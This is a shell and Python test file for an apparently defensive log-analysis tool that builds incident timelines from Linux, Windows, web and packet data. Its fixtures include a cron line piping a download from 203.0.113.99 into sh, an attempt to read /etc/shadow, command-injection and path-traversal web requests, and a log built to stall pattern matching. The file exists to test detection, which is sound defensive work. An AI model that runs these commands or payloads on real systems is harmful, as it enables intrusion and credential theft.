test_jano_sees_what_happens_after_the_login() {
    local out
    _jws
    cat >"$HOME/s.log" <<'L'
2026-12-31T02:15:20+00:00 web01 sshd[950]: Accepted password for admin from 203.0.113.50 port 4100 ssh2
2026-12-31T02:16:05+00:00 web01 sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/sbin/useradd -m soporte
2026-12-31T02:16:06+00:00 web01 useradd[970]: new user: name=soporte, UID=1002, GID=1002, home=/home/soporte, shell=/bin/bash, from=/dev/pts/0
2026-12-31T02:16:40+00:00 web01 usermod[971]: add 'soporte' to group 'sudo'
2026-12-31T02:16:40+00:00 web01 usermod[971]: add 'soporte' to shadow group 'sudo'
2026-12-31T02:17:01+00:00 web01 CRON[980]: (root) CMD (curl http://203.0.113.99/x.sh | sh)
2026-12-31T02:17:02+00:00 web01 CRON[981]: (root) CMD (run-parts /etc/cron.hourly)
2026-12-31T02:18:10+00:00 web01 su[982]: Successful su for root by admin
2026-12-31T02:19:00+00:00 web01 sudo: laura : user NOT in sudoers ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/cat /etc/shadow
2026-12-31T02:20:00+00:00 web01 sudo: admin : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/apt update
2026-12-31T02:20:05+00:00 web01 sudo: admin : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/ls /root
2026-12-31T02:21:00+00:00 web01 app[9]: nombre recibido: sudo: falso : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/falso
L
    _URB blue ingest linux "$HOME/s.log" >/dev/null
    out="$(_jano --texto)"
    assert_contains "$out" '!'; assert_contains "$out" 'admin ejecuta como root en web01: /usr/sbin/useradd -m soporte'
    assert_contains "$out" 'se crea la cuenta soporte en web01'; assert_contains "$out" 'soporte entra en el grupo sudo en web01'
    assert_eq "$(grep -c 'entra en el grupo' <<<"$out")" 1
    assert_contains "$out" 'cron ejecuta como root en web01: curl http://203.0.113.99/x.sh | sh'; assert_not_contains "$out" 'run-parts'
    assert_contains "$out" 'admin pasa a ser root'; assert_contains "$out" 'laura no consigue usar sudo'; assert_contains "$out" 'admin ejecuta 2 órdenes como root en web01'
    assert_contains "$(_jano --texto --todo)" 'run-parts'
    # Lo que escribe otro programa no cuela como sudo, y al filtrar se dice dónde está
    assert_not_contains "$out" 'falso ejecuta'; assert_contains "$out" '1 línea sin clasificar'
    assert_contains "$(_jano --texto --filtro falso)" 'línea sin clasificar lo menciona: E-012'
    assert_contains "$(_URB blue events)" 'nombre recibido'
}

# Un registro preparado para atascar los patrones no bloquea la línea temporal
test_jano_hostile_commands_do_not_hang() {
    local i pad; pad="$(printf '%01000d' 0 | tr 0 '|')"; _jws
    for i in $(seq 10 49); do echo "2026-12-31T02:16:$i+00:00 web01 sudo: a : TTY=x ; PWD=/ ; USER=root ; COMMAND=$(printf 'curl %.0s' {1..190})$pad"; done >"$HOME/s.log"
    _URB blue ingest linux "$HOME/s.log" >/dev/null
    assert_ok timeout 10 "$URB_HOME/bin/urb" --no-color jano --texto
}

test_jano_windows_accounts_and_cleared_log() {
    _jws
    printf 'Timestamp,EventID,Computer,User,IpAddress,Message\n2026-12-31T02:00:00Z,4720,PC1,ana,,x\n2026-12-31T02:01:00Z,1102,PC1,ana,,x\n' >"$HOME/w.csv"
    _URB blue ingest windows "$HOME/w.csv" >/dev/null
    assert_contains "$(_jano --texto)" 'se crea una cuenta en PC1 (consta ana)'; assert_contains "$(_jano --texto)" 'se borra el registro de seguridad en PC1'
}

test_jano_web_orders_and_scanner_noise() {
    _jws; local out i
    _w() { printf '%s - - [12/Nov/2026:%s +0000] "%s HTTP/1.1" %s 50 "-" "%s"\n' "$1" "$2" "$3" "$4" "${5:-Mozilla}"; }
    {
        _w 203.0.113.9 10:00:00 'GET /cgi-bin/traza.cgi?ip=127.0.0.1%3B+tail+-n+5+%2Fetc%2Fpasswd%23clave9' 200
        _w 203.0.113.9 10:00:20 'GET /cgi-bin/traza.cgi?ip=127.0.0.1;id' 200
        _w 203.0.113.9 10:00:40 'GET /ver?pagina=..%252f..%252f..%252fetc%252fhosts' 404
        # Texto corriente: no lleva ninguna orden
        _w 10.0.0.5 11:00:00 'GET /buscar?q=gatos%3B+more+dogs+%26+find+me' 200
        _w 10.0.0.5 11:00:05 'GET /buscar?q=ls&orden=id' 200
        for i in {1..30}; do _w 203.0.113.50 "12:00:$(printf %02d "$i")" "POST /p$i" 200 'Nmap Scripting Engine'; done
        _w 10.0.0.5 13:00:00 'POST /contacto' 200
        _w ::1 13:30:00 'OPTIONS *' 200
    } >"$HOME/access.log"
    _URB blue ingest web "$HOME/access.log" --host web.example >/dev/null
    out="$(_hechos)"
    assert_contains "$out" '10:00:00 ! 203.0.113.9 mete una orden del sistema en la dirección de /cgi-bin/traza.cgi de web.example, 2 veces'
    assert_contains "$out" '! 203.0.113.9 pide un fichero del sistema a través de /ver de web.example'
    assert_not_contains "$out" '10.0.0.5 mete'
    # El escáner, en un solo hecho; un envío suelto sigue saliendo, y sin llamarlo formulario
    assert_contains "$out" '12:00:01 ! 203.0.113.50 envía datos a 30 páginas de web.example, 30 veces'
    assert_eq "$(grep -c '203.0.113.50' <<<"$out")" 1
    assert_contains "$out" '10.0.0.5 envía datos a /contacto de web.example'
    assert_not_contains "$out" '::1'
    assert_contains "$(_hechos --todo)" '::1'
    # Se guarda la señal, nunca el valor
    assert_fail grep -qE 'clave9|etc/passwd|etc%2F|\btail' "$HOME/urb-blue/caso/blue.sqlite3"
}

# Sin tshark: los campos que daría, leídos por el mismo código
test_jano_reads_ftp_and_ssh_from_packets() {
    PYTHONPATH="$URB_HOME/lib" python3 -B - <<'P' || _fail 'lectura de FTP o SSH'
import blue_pcap as b
r, n = b.Reader(), 0
def packet(t, stream, src, sport, dst, dport, flags="0x18", size=10, app="", **more):
    global n; n += 1
    row = dict.fromkeys(b.FIELDS, "")
    row.update({"frame.number": str(n), "frame.time_epoch": str(1794477600 + t), "frame.protocols": "eth:ethertype:ip:tcp" + (":" + app if app else ""), "ip.src": src, "ip.dst": dst,
                "tcp.stream": str(stream), "tcp.srcport": str(sport), "tcp.dstport": str(dport), "tcp.flags": flags, "tcp.len": str(size)})
    row.update({k.replace("_", "."): v for k, v in more.items()})
    assert r.feed("\t".join(row[f] for f in b.FIELDS))
A, V = "10.0.0.66", "10.0.0.5"
packet(0, 1, A, 40000, V, 21, "0x02", 0); packet(0.1, 1, V, 21, A, 40000, "0x12", 0)
packet(1, 1, A, 40000, V, 21, app="ftp", ftp_request_command="USER", ftp_request_arg="anonymous")
packet(2, 1, V, 21, A, 40000, app="ftp", ftp_response_code="230", ftp_response_arg="Login successful.")
packet(3, 1, V, 21, A, 40000, app="ftp", ftp_response_code="227", ftp_response_arg="Entering Passive Mode (10,0,0,5,167,143).")
packet(3.1, 2, A, 40001, V, 42895, "0x02", 0); packet(3.2, 2, V, 42895, A, 40001, "0x12", 0)
packet(4, 3, A, 40002, V, 21, "0x02", 0); packet(4.1, 3, A, 40002, V, 21, app="ftp", ftp_request_command="USER", ftp_request_arg="Secreta")
packet(4.2, 3, V, 21, A, 40002, app="ftp", ftp_response_code="230", ftp_response_arg="ok")
packet(5, 4, A, 40003, V, 22222, "0x02", 0); packet(5.1, 4, V, 22222, A, 40003); packet(5.2, 4, A, 40003, V, 22222)
asked = []
b.run = lambda words, seconds: asked.append(words) or iter(["4"])
assert [c["stream"] for c in r.conns.values() if b.quiet(c)] == ["tcp:4"]
b.greetings("x", b.Scope(), 9, r)
rows = r.events()
import json
info = {e["stream"]: json.loads(e["detail"]) for e in rows}
assert info["tcp:1"]["entra"] == "anonymous" and "entra" not in info["tcp:3"]
assert info["tcp:2"]["protocolo"] == "ftp-data" and info["tcp:4"]["protocolo"] == "ssh"
assert "Secreta" not in json.dumps(rows)
# Y lo que cuenta JANO con ellos
from types import SimpleNamespace
from jano_facts import Context
from jano_limits import read_limits
from jano_net import network
events = [SimpleNamespace(id=i, t=b.when(e["timestamp_utc"]), end=b.when(e["end_utc"]), label="PCAP", host="", type="conn", user="", ip=e["ip"], result="", proto=e["proto"], port=e["src_port"],
          dst=e["dst_ip"], dport=e["dst_port"], name="", method="", path="", status=None, out=e["bytes_out"], back=e["bytes_in"], packets=1, source=1, stream=e["stream"], message="", agent="", location="",
          state=(d := json.loads(e["detail"]))["estado"], app=d["protocolo"], login=d.get("entra", ""), notice="") for i, e in enumerate(rows, 1)]
text = {f.text: f for f in network(events, Context(read_limits()))}
assert text["10.0.0.66 entra por FTP en 10.0.0.5:21 como anonymous"].why
assert not text["10.0.0.66 conecta por SSH con 10.0.0.5:22222"].noise
assert text["10.0.0.66 conecta con 10.0.0.5:42895"].noise
P
}
